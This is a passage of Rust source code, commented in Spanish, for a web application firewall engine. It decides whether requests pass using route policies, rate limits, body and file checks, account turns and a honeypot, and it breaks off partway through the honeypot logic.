//! Decide si una petición pasa.

use crate::{
    accounts::{By, Person},
    activity::Activity,
    behavior::{self, Behavior},
    bots,
    config::{App, BODY, Config, Counted, Failure, Mode, Reach},
    cost::{self, Costs, timed},
    crowds::Hand,
    fields::{self, Fields},
    files::{self, Piece},
    findings::{self, Findings},
    geo::Geo,
    grade,
    honeypot::{self, Bite, Honeypot},
    hooks::{self, Hooks},
    identity::{Account, Cap, Identities, Limits, Session, Who},
    ip,
    lists::Lists,
    memory::Memory as Kept,
    neural,
    reputation::{self, Reputation},
    rules::{self, Hit, Kind, Rule},
    scripts::{Act, Scripts},
    secrets::Secrets,
    stats::{Done, Seen, Stats, clip, device_of, route_of},
    store::{
        self, Access, AccountBlock, Action, AppSettings, Bans, Block, DAY, Event, HOUR, MINUTE,
        Store, Turns, now,
    },
    tools::Scene,
    usage::{Usage, Use},
};
use hyper::HeaderMap;
use ipnet::IpNet;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::{
    collections::{HashMap, HashSet},
    hash::{Hash, Hasher},
    net::IpAddr,
    sync::{Arc, Mutex, MutexGuard},
};

/// Eventos por IP y minuto que se guardan: un escáner manda miles iguales.
const EVENTS_PER_MINUTE: u32 = 20;
/// Buscar rutas a ciegas: muchas distintas que no existen en este tiempo, y que sean más de la mitad de lo que pide.
/// Cuántas, y lo de las demás que cuentan algo: `rules::AMOUNTS`.
/// En 20 días de tráfico real ninguna persona llegó ahí; a una app que falla le pasa siempre en las mismas rutas.
const WANDER_WINDOW: u64 = 5 * MINUTE;
/// Las IP que se recuerdan de cada proyecto para saber si está caído.
const MAX_HEALTH: usize = 5_000;
/// Las últimas IP de una cuenta que se recuerdan, o más si su regla cuenta más.
const SEATS: usize = 50;
/// Con tantas respuestas buenas bajo una carpeta, lo que sigue es un dato (`/icon/<sitio>`), no una ruta.
const PARENT_OK: u8 = 3;

pub struct Engine {
    pub config: Config,
    pub geo: Geo,
    pub activity: Activity,
    pub lists: Lists,
    pub reputation: Arc<Reputation>,
    pub honeypot: Honeypot,
    /// Las rutas que un señuelo podría imitar, y si la app las usa (`uses`)
    served: Mutex<HashMap<(String, String), (u64, bool)>>,
    pub fields: Fields,
    /// Cómo se usa cada ruta
    pub usage: Usage,
    /// Lo que le falta a la app
    pub findings: Findings,
    pub scripts: Scripts,
    pub hooks: Hooks,
    /// Lo que recuerdan las reglas propias y el código de cada proyecto
    pub kept: Arc<Kept>,
    pub secrets: Arc<Secrets>,
    pub identities: Arc<Identities>,
    pub costs: Arc<Costs>,
    builtin: Vec<IpNet>,
    store: Mutex<Store>,
    memory: Mutex<Memory>,
    stats: Mutex<Stats>,
    behavior: Mutex<Behavior>,
}

/// Contadores que no importa perder al reiniciar.
#[derive(Default)]
struct Memory {
    minute: u64,
    /// (proyecto o ruta, IP) → peticiones en este minuto
    requests: HashMap<(String, IpNet), u32>,
    events: HashMap<IpNet, u32>,
    /// (IP, si fue en el cuerpo)
    strikes: HashMap<(IpNet, bool), Vec<u64>>,
    /// (proyecto, origen, IP) → hora en que se registró: quien navega con VPN no llena la lista de ataques
    origins: HashMap<(String, &'static str, String), u64>,
    wander: HashMap<(String, IpNet), Wander>,
    /// (respuesta, proyecto, IP) → desde cuándo, y los intentos distintos que la recibieron
    errors: HashMap<(u16, String, IpNet), (u64, HashSet<u64>)>,
    /// Proyecto → a quién le contesta y a quién le falla
    health: HashMap<String, Health>,
    /// Tokens distintos de `Authorization` que no abren sesión y la app rechazó, por proyecto e IP
    tokens: HashMap<(String, IpNet), (u64, HashSet<u64>)>,
    /// (proyecto, usuario) → de dónde ha llegado en la última hora
    places: HashMap<(String, String), Vec<Seat>>,
    /// (proyecto, usuario o cliente, ruta) → quién tiene el turno; sin ruta, vale en todas
    turns: HashMap<TurnKey, Held>,
    /// Consultas de nginx de este minuto: al pasar a `index.html` repite la misma
    asked: HashMap<String, Verdict>,
    /// Las que rechazó `consult` y nginx todavía no trae de vuelta (`refused`)
    refused: HashMap<String, Seen>,
}

/// Una IP desde donde se usó una cuenta.
struct Seat {
    net: IpNet,
    /// Vacío si no se sabe, o si es de una VPN: esa no dice dónde está la persona
    cc: String,
    last: u64,
}

/// A cuántas IP les contesta una app y a cuáles les falla, en este rato y el anterior. Cada error va aparte: unos
/// probando claves no hacen parecer caída la app.
#[derive(Default)]
struct Health {
    since: u64,
    now: (HashSet<IpNet>, HashSet<(u16, IpNet)>),
    before: (HashSet<IpNet>, HashSet<(u16, IpNet)>),
}

impl Health {
    fn add(&mut self, client: IpNet, error: Option<u16>) {
        let at = now();
        if at - self.since > WANDER_WINDOW {
            self.before = std::mem::take(&mut self.now);
            self.since = at;
        }
        if self.now.0.len() < MAX_HEALTH {
            self.now.0.insert(client);
            if let Some(code) = error {
                self.now.1.insert((code, client));
            }
        }
    }

    /// Le contesta ese error a casi todos: el problema es la app, no quien la usa.
    fn down(&self, code: u16) -> bool {
        let all = self.now.0.union(&self.before.0).count();
        let failed = (self.now.1.union(&self.before.1))
            .filter(|(c, _)| *c == code)
            .count();
        failed >= 5 && failed * 2 > all
    }
}

/// Lo que le ha respondido la app a una IP en los últimos minutos.
#[derive(Default)]
struct Wander {
    since: u64,
    total: u32,
    missing: u32,
    routes: HashSet<String>,
    good: HashMap<String, u8>,
}

/// Lo que vale para una petición: el archivo del proyecto, encima el panel y encima la ruta.
struct Policy {
    /// Del proyecto: con `Off` no se hace nada; sin `Block` ni `Deny` nada se rechaza por bloqueo, exceso, origen o acceso
    project: Mode,
    mode: Mode,
    body: Mode,
    flood: u32,
    flood_by: Counted,
    rules: HashMap<String, Mode>,
    route: Special,
    countries: Vec<String>,
    countries_only: bool,
    networks: Vec<String>,
    traps: Vec<String>,
    /// Las del honeypot; ninguna si está apagado
    baits: Vec<String>,
    /// Lo que puede medir un cuerpo, en MB, donde la ruta no diga otra cosa
    max_mb: u32,
}

impl Policy {
    /// Cómo está una regla en esta ruta.
    fn rule(&self, id: &str, kind: &str) -> Mode {
        if self.route.skip.iter().any(|k| k == kind) {
            return Mode::Off;
        }
        let own = self.rules.get(id).copied();
        own.or(rules::default_mode(id)).unwrap_or(Mode::Block)
    }

    /// Qué se hace con lo que encuentra esta regla: lo más suave entre ella y `mode`.
    fn act(&self, mode: Mode, rule: &Rule) -> Mode {
        let both = [mode, self.rule(rule.id, &store::kind_name(rule.kind))];
        if !both.iter().all(|m| m.stops()) {
            Mode::Monitor
        } else if both.contains(&Mode::Deny) {
            Mode::Deny
        } else {
            Mode::Block
        }
    }

    /// Lo que encuentra `look`; si es algo suave, lo más fuerte que haya: una regla que solo registra no tapa a la que
    /// bloquea.
    fn strongest(&self, mode: Mode, look: Look) -> Option<Hit> {
        let hit = look(&|rule| self.applies(rule))?;
        let act = self.act(mode, hit.rule);
        let harder = match act {
            Mode::Monitor if mode.stops() => {
                look(&|rule| self.applies(rule) && self.act(mode, rule).stops())
            }
            _ => None,
        };
        let hit = harder.unwrap_or(hit);
        if mode == Mode::Block && self.act(mode, hit.rule) == Mode::Deny {
            let worst = look(&|rule| self.applies(rule) && self.act(mode, rule) == Mode::Block);
            return worst.or(Some(hit));
        }
        Some(hit)
    }

    /// Lo del texto del cuerpo: su propio modo, si lo de la dirección detiene algo.
    fn in_body(&self) -> Mode {
        self.body.when(self.mode.stops())
    }

    /// Hay rutas que en una app son un escaneo y en otra son suyas (`rules::MAYBE`): donde se ve la respuesta, se espera.
    /// Con el honeypot no: la app no puede enterarse de lo que él contesta.
    fn waits(&self, app: &App) -> bool {
        let lured = self.rules.get(rules::HONEYPOT);
        app.upstream.is_some() && lured.is_none_or(|m| *m == Mode::Off)
    }

    fn applies(&self, rule: &'static Rule) -> bool {
        self.rule(rule.id, &store::kind_name(rule.kind)) != Mode::Off
    }
}

fn lures(own: &AppSettings) -> bool {
    let mode = own.rules.get(rules::HONEYPOT);
    mode.is_some_and(|m| *m != Mode::Off)
}

/// A quiénes de los que rechaza esto contesta el honeypot, y si lo pidió una regla propia del proyecto.
fn goes(own: &AppSettings, kind: &str, rule: &str) -> (store::Lured, bool) {
    let origin = rules::origin(rule, kind);
    let mut key = origin.to_string();
    if origin == rules::CUSTOM {
        // un bloqueo guarda el nombre, que es lo que se lee
        let custom = own.custom.iter().find(|c| c.name == rule);
        key = custom.map_or(key, |c| format!("{}:{}", rules::CUSTOM, c.id));
    }
    let set = own.lured.get(&key).copied();
    let sent = origin == rules::CUSTOM && set == Some(store::Lured::All);
    (set.unwrap_or_else(|| rules::lured(origin)), sent)
}

/// Algo que se revisa con las reglas que se le digan.
type Look<'a> = &'a dyn Fn(&dyn Fn(&'static Rule) -> bool) -> Option<Hit>;

/// Las de archivos se miran todas juntas.
const FILES: &str = "file";

/// Lo que hay que saber para revisar un cuerpo mientras pasa, sin volver al motor.
pub struct Screen {
    policy: Policy,
    app: String,
    costs: Arc<Costs>,
}

impl Screen {
    /// Un archivo es lo que es: no espera a que el proyecto bloquee por el texto del cuerpo.
    fn mode(&self, hit: &Hit) -> Mode {
        if hit.rule.kind != Kind::File {
            return self.policy.in_body();
        }
        Mode::Block.when(self.policy.mode.stops())
    }

    pub fn stops(&self, hit: &Hit) -> bool {
        self.policy.act(self.mode(hit), hit.rule).stops()
    }

    /// Lo que encuentra en estos pedazos; si algo se rechaza, eso.
    pub fn look(&self, pieces: &[Piece]) -> Option<Hit> {
        let _meter = self.costs.start(&self.app, false);
        let applies = |rule: &'static Rule| self.policy.applies(rule);
        let mut first = None;
        for p in pieces {
            let mut hit = timed(FILES, || {
                files::inspect(&p.names, &p.kind, &p.head, &applies)
            });
            if hit.is_none() && !p.file {
                let text = String::from_utf8_lossy(&p.head);
                hit = timed(FILES, || files::embedded(&text, &applies));
                // los del comienzo ya los vio `check_body`
                if hit.is_none() && p.at >= rules::MAX_BODY && self.policy.body != Mode::Off {
                    let mode = self.policy.in_body();
                    hit = (self.policy)
                        .strongest(mode, &|rules| rules::inspect_body(&text, false, rules));
                }
            }
            let Some(hit) = hit else { continue };
            if self.stops(&hit) {
                return Some(hit);
            }
            first.get_or_insert(hit);
        }
        first
    }

    /// Lo que puede medir el cuerpo, en MB, y qué se hace al pasarse.
    pub fn most(&self) -> Option<(u32, Mode)> {
        let _meter = self.costs.start(&self.app, false);
        timed(rules::SIZE, || self.size())
    }

    fn size(&self) -> Option<(u32, Mode)> {
        let policy = &self.policy;
        let stop = policy.mode.stops();
        if policy.route.skip.iter().any(|k| k == rules::SIZE) {
            return None;
        }
        let mode = policy.rule(rules::SIZE, rules::SIZE);
        if let Some(own) = policy.route.max_mb {
            // el de la ruta siempre detiene
            let mode = if mode == Mode::Block {
                mode
            } else {
                policy.route.act(rules::SIZE)
            };
            return Some((own, mode.when(stop)));
        }
        (mode != Mode::Off).then_some((policy.max_mb, mode.when(stop)))
    }

    /// Lo que trae no es de lo que recibe la ruta: qué es, y qué se hace.
    pub fn refuses(&self, headers: &HeaderMap) -> Option<(String, Mode)> {
        let only = &self.policy.route.accepts;
        let kind = crate::body::kind_of(headers);
        if only.is_empty() || only.iter().any(|k| k == kind) {
            return None;
        }
        let said = headers.get(hyper::header::CONTENT_TYPE);
        let said = said.and_then(|v| v.to_str().ok()).unwrap_or("");
        let act = self.policy.route.act(rules::TYPE);
        Some((clip(said, 80), act.when(self.policy.mode.stops())))
    }

    /// Los archivos en base64 de un texto.
    pub fn embedded(&self, text: &str) -> Option<Hit> {
        let _meter = self.costs.start(&self.app, false);
        timed(FILES, || {
            files::embedded(text, &|rule| self.policy.applies(rule))
        })
    }
}

/// Lo especial de una ruta, juntando todo lo que la cubre.
#[derive(Default)]
struct Special {
    /// Dónde se puso el límite (sus peticiones se cuentan juntas) y cuál es
    limit: Option<(String, u32)>,
    access: Access,
    off: bool,
    groups: Vec<String>,
    mode: Option<Mode>,
    body: Option<Mode>,
    skip: Vec<String>,
    single: bool,
    parallel: bool,
    max_mb: Option<u32>,
    accepts: Vec<String>,
    customers: Vec<String>,
    block: Vec<String>,
    surge: Option<u32>,
}

impl Special {
    /// Qué se hace con quien no cumple uno de los límites de la ruta (`rules::ROUTE_LIMITS`).
    fn act(&self, id: &str) -> Mode {
        match self.block.iter().any(|b| b == id) {
            true => Mode::Block,
            false => Mode::Deny,
        }
    }
}

/// De lo general (`* /v1/*`) a lo exacto: lo más específico manda en lo que diga, y lo que no diga lo hereda. Lo que no
/// se revisa se suma: ponerle un límite a una ruta no le quita la excepción de su grupo.
fn special(own: &AppSettings, r: &Request) -> Special {
    special_at(own, r.method, r.uri)
}

fn special_at(own: &AppSettings, method: &str, uri: &str) -> Special {
    let mut all = Special::default();
    if own.routes.is_empty() {
        return all;
    }
    // las apps no distinguen mayúsculas ni la barra del final: aquí tampoco
    let route = route_of(method, uri).to_ascii_lowercase();
    let path = route.split_once(' ').map_or("", |(_, p)| p);
    // sin cambiar los identificadores: `{token:24+}` mira el largo de verdad
    let raw = percent_encoding::percent_decode_str(uri.split('?').next().unwrap_or(""))
        .decode_utf8_lossy()
        .to_ascii_lowercase();
    let matches = |pattern: &str| {
        let pattern = pattern.to_ascii_lowercase();
        let (method, wanted) = pattern.split_once(' ').unwrap_or(("*", &pattern));
        (method == "*" || route.starts_with(&format!("{method} ")))
            && if wanted.contains('{') {
                fits(wanted, &raw)
            } else {
                match wanted.strip_suffix("/*") {
                    Some(start) => path
                        .strip_prefix(start)
                        .is_some_and(|rest| rest.starts_with('/') || rest.is_empty()),
                    None => path == wanted,
                }
            }
    };
    let mut found: Vec<_> = own.routes.iter().filter(|(p, _)| matches(p)).collect();
    // la más honda; ahí, la que tiene menos `{…}`; y a igual dirección, la que dice el método
    found.sort_by_key(|(p, _)| {
        let (method, path) = p.split_once(' ').unwrap_or(("*", p));
        let open = std::cmp::Reverse(path.matches('{').count());
        let depth = path.matches('/').count();
        (
            !path.ends_with("/*"),
            depth,
            open,
            path.len(),
            method != "*",
        )
    });
    let plain = is_plain(uri);
    for (pattern, s) in found {
        if let Some(limit) = s.limit {
            all.limit = Some((pattern.clone(), limit));
        }
        if s.access == Access::Trusted || s.access == Access::Open && plain {
            all.access = s.access;
            all.groups = s.groups.clone();
        }
        all.off |= s.off;
        all.single |= s.single;
        all.parallel |= s.parallel;
        all.max_mb = s.max_mb.or(all.max_mb);
        for id in &s.block {
            if !all.block.contains(id) {
                all.block.push(id.clone());
            }
        }
        all.surge = s.surge.or(all.surge);
        if !s.accepts.is_empty() {
            all.accepts = s.accepts.clone();
        }
        if !s.customers.is_empty() {
            all.customers = s.customers.clone();
        }
        all.mode = s.mode.or(all.mode);
        all.body = s.body.or(all.body);
        all.skip.extend(s.skip.iter().cloned());
    }
    all
}

/// `{nombre}` es un tramo cualquiera, uno solo; `{nombre:24+}`, uno de letras, números, `-` y `_` con 24 o más. `None` si
/// está mal escrito.
pub fn slot(part: &str) -> Option<usize> {
    let inside = part.strip_prefix('{')?.strip_suffix('}')?;
    let (name, least) = match inside.split_once(':') {
        Some((name, least)) => (name, least.strip_suffix('+')?.parse().ok()?),
        None => (inside, 0),
    };
    let word = |c: char| c.is_ascii_alphanumeric() || c == '_' || c == '-';
    let good = !name.is_empty() && name.chars().all(word);
    (good && (least > 0 || !inside.contains(':')) && least <= 200).then_some(least)
}

/// ¿La dirección cabe en un patrón con `{…}`? Los dos en minúsculas.
fn fits(wanted: &str, path: &str) -> bool {
    let (wanted, folder) = match wanted.strip_suffix("/*") {
        Some(start) => (start, true),
        None => (wanted, false),
    };
    let wanted: Vec<&str> = wanted.split('/').collect();
    let parts: Vec<&str> = path.trim_end_matches('/').split('/').collect();
    let word = |c: char| c.is_ascii_alphanumeric() || c == '_' || c == '-';
    (parts.len() == wanted.len() || folder && parts.len() > wanted.len())
        && wanted.iter().zip(&parts).all(|(w, part)| match slot(w) {
            Some(0) => !part.is_empty(),
            Some(least) => part.len() >= least && part.chars().all(word),
            // `12` se guardó como `:id`, y `a.js` como `*.js`
            None => *w == *part || route_of("GET", &format!("/{part}")) == format!("GET /{w}"),
        })
}

/// ¿La app va a leer esta dirección tal como está escrita? `/login/../admin` empieza por `/login`, pero puede terminar en
/// `/admin`: una así no aprovecha que `/login` esté abierta.
fn is_plain(uri: &str) -> bool {
    let mut path = uri.split('?').next().unwrap_or("").to_string();
    for _ in 0..3 {
        path = percent_encoding::percent_decode_str(&path)
            .decode_utf8_lossy()
            .into_owned();
    }
    !path.contains(['\\', ';', '#', '%', '\u{fffd}'])
        && !path.contains("//")
        && !path.contains(char::is_control)
        && !path
            .split('/')
            .any(|part| part.starts_with("..") || part == ".")
}

/// Encabezados que pone nginx para hablar con el WAF: no los mandó quien visita.
const INNER: [&str; 5] = [
    "x-original-uri",
    "x-original-method",
    "x-request-id",
    "x-real-ip",
    "connection",
];

pub struct Request<'a> {
    pub app: &'a App,
    pub ip: IpAddr,
    pub method: &'a str,
    pub uri: &'a str,
    pub agent: &'a str,
    /// Todos, para las reglas propias
    pub headers: Option<&'a HeaderMap>,
    /// De quién es, si el proyecto tiene `[identity]`
    pub session: Session,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Verdict {
    Pass,
    /// 403
    Deny,
    /// 503: la ruta está apagada
    Off,
    /// 429: la IP quedó frenada
    Slow,
    /// 429: pasó el límite de una ruta en este minuto
    Wait,
    /// 429: la misma cuenta tiene otra igual en curso
    Busy,
    /// 413: el cuerpo es más grande de lo que acepta la ruta
    Big,
    /// 415: la ruta no recibe ese tipo de contenido
    Kind,
    /// 503: no se pudo saber de quién es, y sin eso no pasa
    Unsure,
}

/// Lo que se sabe de una petición antes de mirar qué pide.
pub struct Entered {
    pub verdict: Verdict,
    pub seen: Seen,
    /// Cuántas lleva en este minuto; `None` = no hay nada más que revisarle
    pub count: Option<u32>,
}

/// Donde quedan los turnos mientras se le pasa el puesto a otro.
const TURNS: &str = "turns.json";

fn left_turns(dir: &std::path::Path) -> HashMap<TurnKey, Held> {
    let path = dir.join(TURNS);
    let read = std::fs::read(&path).ok();
    let _ = std::fs::remove_file(&path);
    let turns: Option<Vec<(TurnKey, Held)>> =
        read.and_then(|bytes| serde_json::from_slice(&bytes).ok());
    turns.unwrap_or_default().into_iter().collect()
}

type TurnKey = (String, String, String);

/// Quién tiene un turno.
#[derive(Clone, Serialize, Deserialize)]
struct Held {
    /// Para que el que ya venció no suelte el del siguiente
    id: String,
    since: u64,
    until: u64,
    route: String,
    ip: IpAddr,
}

/// El turno de una cuenta. Si no se suelta (la app no respondió, o quien pedía cortó: puede seguir trabajando), vence
/// solo a los `Turns::MOST` segundos de tomado.
#[must_use]
pub struct Turn {
    engine: Arc<Engine>,
    key: TurnKey,
    id: String,
    /// Lo que sigue ocupado después de responder, en milisegundos
    linger: u64,
}

impl Turn {
    /// `done` = la app la atendió. Si no, repetirla no hace daño y no hay que esperar.
    pub fn release(self, done: bool) {
        let mut memory = lock(&self.engine.memory);
        let Some(held) = memory.turns.get_mut(&self.key).filter(|h| h.id == self.id) else {
            return;
        };
        if done && self.linger > 0 {
            held.until = now() + self.linger;
        } else {
            memory.turns.remove(&self.key);
        }
    }
}

/// Un candado envenenado (un pánico con él tomado) no debe dejar al WAF rechazando todo.
fn lock<T>(mutex: &Mutex<T>) -> MutexGuard<'_, T> {
    mutex.lock().unwrap_or_else(|e| e.into_inner())
}

/// Lo que trae `Authorization`.
fn credential<'a>(r: &'a Request) -> Option<&'a [u8]> {
    let value = r.headers?.get("authorization")?.as_bytes();
    (!value.is_empty()).then_some(value)
}

impl Engine {
    pub fn new(config: Config, mut store: Store, stats: Stats) -> Self {
        let mut builtin = config.trusted_nets();
        builtin.extend(
            ["127.0.0.0/8", "::1"]
                .iter()
                .filter_map(|n| ip::parse_net(n)),
        );
        store.keep_body(&config.apps);
        let behavior = Behavior::new(&config.data_dir, now());
        let scripts = Scripts::default();
        for (app, own) in &store.state.apps {
            scripts.set(app, &own.custom);
        }
        let hooks = Hooks::default();
        // un sitio estático no pasa por aquí con su cuerpo ni su respuesta
        for app in config.apps.iter().filter(|a| a.upstream.is_some()) {
            let own = store.state.apps.get(&app.id);
            let code = own.and_then(|o| o.code.as_ref()).filter(|c| c.on);
            hooks.set(&app.id, code.map(|c| c.text.as_str()));
        }
        let ids = config.apps.iter().map(|a| a.id.as_str());
        let secrets = Arc::new(Secrets::open(&config.data_dir, ids));
        let memory = Memory {
            turns: left_turns(&config.data_dir),
            ..Memory::default()
        };
        Self {
            scripts,
            hooks,
            secrets,
            kept: Arc::new(Kept::open(&config.data_dir)),
            costs: Arc::default(),
            identities: Arc::new(Identities::new(&config)),
            geo: Geo::new(config.geo_db.clone(), &config.data_dir),
            activity: Activity::open(&config.data_dir),
            lists: Lists::new(config.lists.clone()),
            reputation: Arc::new(Reputation::new(&config.data_dir)),
            honeypot: Honeypot::open(&config.data_dir),
            served: Mutex::default(),
            fields: Fields::open(&config.data_dir),
            usage: Usage::open(&config.data_dir),
            findings: Findings::open(&config.data_dir),
            config,
            builtin,
            store: Mutex::new(store),
            memory: Mutex::new(memory),
            stats: Mutex::new(stats),
            behavior: Mutex::new(behavior),
        }
    }

    pub fn behavior(&self) -> MutexGuard<'_, Behavior> {
        lock(&self.behavior)
    }

    /// Resume y guarda las horas que ya pasaron.
    pub fn settle(&self, stop: bool) -> std::io::Result<()> {
        behavior::settle(&self.behavior, now(), stop)
    }

    /// Aprende de cada proyecto, de a uno, con la CPU y la RAM que se le dieron. En un hilo aparte y de última en la
    /// fila: ni las solicitudes ni el apagado lo esperan.
    pub fn learn(self: &Arc<Self>) {
        if !self.behavior().due(now()) {
            return;
        }
        let engine = self.clone();
        let work = move || {
            behavior::polite();
            // si algo falla, se intenta de nuevo cuando vuelva a tocar
            let study = std::panic::AssertUnwindSafe(|| engine.study());
            if std::panic::catch_unwind(study).is_err() {
                eprintln!("{{\"level\":\"error\",\"msg\":\"la red neuronal no pudo aprender\"}}");
            }
            engine.behavior().rest();
        };
        let named = std::thread::Builder::new().name("garita-aprende".into());
        if named.spawn(work).is_err() {
            self.behavior().rest();
        }
    }

    /// Lo que alguien les hizo a los grupos en el panel.
    fn hand(&self, app: &str) -> Hand {
        let store = self.store();
        let own = store.state.apps.get(app);
        own.map(|o| Hand {
            names: o.crowds.clone(),
            moved: o.moved.clone(),
        })
        .unwrap_or_default()
    }

    fn study(&self) {
        let dir = self.behavior().dir();
        behavior::clean(&dir, now());
        let on = |app: &&App| {
            let store = self.store();
            let own = store.state.apps.get(&app.id);
            let mode = own.and_then(|o| o.rules.get(rules::BEHAVIOR)).copied();
            !app.private && mode != Some(Mode::Off)
        };
        for app in self.config.apps.iter().filter(on) {
            let of = behavior::Lessons {
                app: app.id.clone(),
                cpu: self.amount(&app.id, rules::BEHAVIOR_CPU) as u32,
                ram: self.amount(&app.id, rules::BEHAVIOR_RAM) as u32,
                hand: self.hand(&app.id),
            };
            let (fresh, old) = self.behavior().lacks(&app.id, now());
            if fresh {
                let saved = behavior::recall(&dir, &of, now());
                self.behavior().restore(&app.id, saved);
            }
            if old && let Some(new) = behavior::study(&dir, &of, now()) {
                let moved = self.hand(&app.id).moved;
                self.behavior().learned(&app.id, new, &moved);
            }
        }
    }

    pub fn store(&self) -> MutexGuard<'_, Store> {
        lock(&self.store)
    }

    /// Desde cuánto actúa una regla de `rules::AMOUNTS` en este proyecto.
    fn amount(&self, app: &str, id: &str) -> usize {
        let store = self.store();
        let own = store.state.apps.get(app);
        let own = own.and_then(|o| o.amounts.get(id)).copied();
        own.or(rules::amount_of(id).map(|a| a.normal))
            .unwrap_or(u32::MAX) as usize
    }

    pub fn stats(&self) -> MutexGuard<'_, Stats> {
        lock(&self.stats)
    }

    pub fn builtin(&self) -> &[IpNet] {
        &self.builtin
    }

    pub fn is_trusted(&self, net: &IpNet, app: &str) -> bool {
        self.builtin.iter().any(|t| t.contains(net)) || self.store().is_trusted(net, app)
    }

    /// No se revisa ni se bloquea: por su IP o por su cuenta.
    fn is_friend(&self, r: &Request, client: &IpNet) -> bool {
        self.is_trusted(client, &r.app.id)
            || r.session
                .account()
                .is_some_and(|a| self.store().is_trusted_account(&r.app.id, &a.who))
    }

    /// Los ajustes del proyecto que valen: los del panel por encima de su archivo.
    pub fn settings(&self, app: &App) -> (Mode, Mode, u32) {
        let store = self.store();
        let own = store.state.apps.get(&app.id);
        (
            own.and_then(|o| o.mode).unwrap_or(app.mode),
            own.and_then(|o| o.body).or(app.body).unwrap_or(BODY),
            own.and_then(|o| o.flood_per_minute)
                .unwrap_or(app.flood_per_minute),
        )
    }

    /// Qué hace el proyecto con lo que no se puede revisar.
    pub fn strict(&self, app: &App) -> bool {
        let store = self.store();
        let own = store.state.apps.get(&app.id);
        own.and_then(|o| o.on_failure).unwrap_or(app.on_failure) == Failure::Reject
    }

    /// Hasta dónde llega el bloqueo de una IP.
    pub fn reach(&self, app: &App) -> Reach {
        let store = self.store();
        let own = store.state.apps.get(&app.id);
        own.and_then(|o| o.block_reach).unwrap_or(app.block_reach)
    }

    /// Por quién se cuentan las solicitudes de un minuto.
    pub fn flood_by(&self, app: &App) -> Counted {
        let store = self.store();
        let own = store.state.apps.get(&app.id);
        own.and_then(|o| o.flood_by).unwrap_or(app.flood_by)
    }

    /// Cuánto duran sus bloqueos.
    pub fn bans(&self, app: &str) -> Bans {
        let store = self.store();
        store
            .state
            .apps
            .get(app)
            .map(|o| o.bans)
            .unwrap_or_default()
    }

    /// El tamaño máximo del proyecto en MB; `None` si la regla está apagada.
    pub fn max_mb(&self, app: &str) -> Option<usize> {
        let mode = {
            let store = self.store();
            let own = store.state.apps.get(app);
            own.and_then(|o| o.rules.get(rules::SIZE)).copied()
        };
        let mode = mode.or(rules::default_mode(rules::SIZE));
        (mode != Some(Mode::Off)).then(|| self.amount(app, rules::SIZE))
    }

    fn policy(&self, r: &Request) -> Policy {
        let (project, body, flood) = self.settings(r.app);
        let store = self.store();
        let own = store.state.apps.get(&r.app.id);
        let route = own.map(|o| special(o, r)).unwrap_or_default();
        Policy {
            project,
            mode: route.mode.unwrap_or(project),
            body: route.body.unwrap_or(body),
            flood,
            flood_by: own.and_then(|o| o.flood_by).unwrap_or(r.app.flood_by),
            rules: own.map(|o| o.rules.clone()).unwrap_or_default(),
            countries: own.map(|o| o.countries.clone()).unwrap_or_default(),
            countries_only: own.is_some_and(|o| o.countries_only),
            networks: own.map(|o| o.networks.clone()).unwrap_or_default(),
            traps: own.map(|o| o.traps.clone()).unwrap_or_default(),
            baits: own
                .filter(|o| lures(o))
                .map(|o| o.honeypot.clone())
                .unwrap_or_default(),
            max_mb: own
                .and_then(|o| o.amounts.get(rules::SIZE).copied())
                .or(rules::amount_of(rules::SIZE).map(|a| a.normal))
                .unwrap_or(u32::MAX),
            route,
        }
    }

    /// La cuenta como se guarda; de un proyecto privado, nada.
    fn who(&self, r: &Request) -> Option<Arc<Who>> {
        let account = r.session.account().filter(|_| !r.app.private)?;
        Some(account.who.clone())
    }

    /// De quién es la sesión: se le pregunta a la app. No por quien igual no va a entrar.
    pub async fn session(&self, r: &Request<'_>) -> Session {
        let Some(headers) = r.headers.filter(|_| r.app.identity.is_some()) else {
            return Session::None;
        };
        let policy = self.policy(r);
        let client = ip::client_net(r.ip);
        let blocked = || {
            let mut store = self.store();
            // puede ser una cuenta de confianza en una IP bloqueada
            !store.trusts_accounts(&r.app.id) && store.block_of(&client, &r.app.id).is_some()
        };
        if policy.project == Mode::Off || policy.route.off || blocked() {
            return Session::None;
        }
        let about = || {
            let mut about = self.described(json!({ "userAgent": r.agent }), r.ip, r.agent);
            about["bot"] = json!(bots::find(r.agent, r.headers, r.ip, &self.lists).map(|b| b.id));
            about
        };
        let ids = &self.identities;
        let strict = self.strict(r.app);
        let session = ids.of(r.app, r.ip, r.uri, headers, strict, about).await;
        if let Some(account) = session.account() {
            self.store().learn(&r.app.id, &account.fields);
        }
        session
    }

    /// ¿Tiene prendido el honeypot?
    pub fn lures(&self, app: &App) -> bool {
        self.store().state.apps.get(&app.id).is_some_and(lures)
    }

    /// Una petición que ya se rechazó: ¿la contesta el honeypot? Sí la de toda IP bloqueada, sea cual sea la regla que la
    /// bloqueó, y la de un ataque claro aunque su IP siga libre.
    pub fn lure(&self, r: &Request, seen: &Seen, body: Option<&str>) -> Option<Bite> {
        if !self.lures(r.app) || seen.tag == "off" {
            return None;
        }
        let client = ip::client_net(r.ip);
        let block = {
            let mut store = self.store();
            let block = store.block_of(&client, &r.app.id);
            block.map(|b| (b.kind.clone(), b.rule.clone()))
        };
        let clear = |kind: &str| {
            kind == rules::HONEYPOT
                || rules::is_attack(kind) && !["encoded", "graphql"].contains(&kind)
        };
        // por su fama ya se sabe a qué viene, aunque no haya atacado aquí
        let bad = |kind: &str| clear(kind) || kind == rules::REPUTATION;
        let own = self.store().state.apps.get(&r.app.id).cloned()?;
        let bait = rules::within(r.uri, &own.honeypot).is_some() || self.honeypot.answers(r.uri);
        let (kind, rule) = match &block {
            Some((kind, rule)) => (kind.as_str(), rule.as_str()),
            None => (seen.kind.as_str(), seen.rule.as_str()),
        };
        let (to, sent) = goes(&own, kind, rule);
        let caught = match block {
            Some(_) => to >= store::Lured::Blocked,
            None if rules::is_attack(kind) || kind == rules::HONEYPOT => {
                seen.tag == "attack" && clear(kind) && to == store::Lured::All
            }
            None => seen.stopped && to == store::Lured::All,
        };
        // sus rutas las contesta siempre; y a una IP bloqueada también se le mira qué intenta ahora
        if !caught && !bait && block.is_none() {
            return None;
        }
        let mut bite = Bite {
            why: kind.to_string(),
            bait,
            own: !bait && self.uses(&r.app.id, r.uri),
            sent,
            off: own.decoys_off.clone(),
            ..Bite::default()
        };
        // una ruta conocida o el nombre de una herramienta dicen quién es; el SQL o el comando, a qué viene: eso manda
